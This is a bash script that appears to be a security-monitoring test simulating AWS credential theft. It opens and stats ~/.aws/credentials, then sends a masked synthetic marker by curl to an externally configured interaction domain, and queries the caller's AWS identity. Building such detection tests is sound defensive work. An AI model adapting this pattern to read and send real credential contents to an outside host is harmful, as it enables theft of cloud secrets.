
#!/usr/bin/env bash
set -euo pipefail

: "${OAST_DOMAIN:?Set OAST_DOMAIN before running}"

PROFILE="dev-junior"
CRED_PATH="$HOME/.aws/credentials"
RUN_ID="SOC-$(date -u +%Y%m%dT%H%M%SZ)"

# Synthetic data only: retain first half, mask second half.
SYNTHETIC_MARKER="SYNTHETIC_AWS_SECRET_DEMO_2026_ABCDEF0123456789"
KEEP=$(( (${#SYNTHETIC_MARKER} + 1) / 2 ))
MASKED="${SYNTHETIC_MARKER:0:KEEP}$(printf '%*s' \
  "$(( ${#SYNTHETIC_MARKER} - KEEP ))" '' | tr ' ' '*')"

echo "[1] Execution context"
echo "Run ID: $RUN_ID"
whoami
hostname
date -u

echo "[2] Credential file metadata"
stat "$CRED_PATH"

echo "[3] Credential file open test"
: < "$CRED_PATH"
echo "Credential file opened; content was not read"

echo "[4] Synthetic marker"
echo "$MASKED"

echo "[5] Controlled outbound interaction"
curl -sS --max-time 15 \
  -o /dev/null \
  -w 'HTTP status: %{http_code}\n' \
  "https://${OAST_DOMAIN}/soc-test/${RUN_ID}/${MASKED}"

echo "[6] AWS identity verification"
aws sts get-caller-identity \
  --profile "$PROFILE" \
  --region ap-southeast-1

echo "[7] Completed"
echo "Run ID: $RUN_ID"
date -u
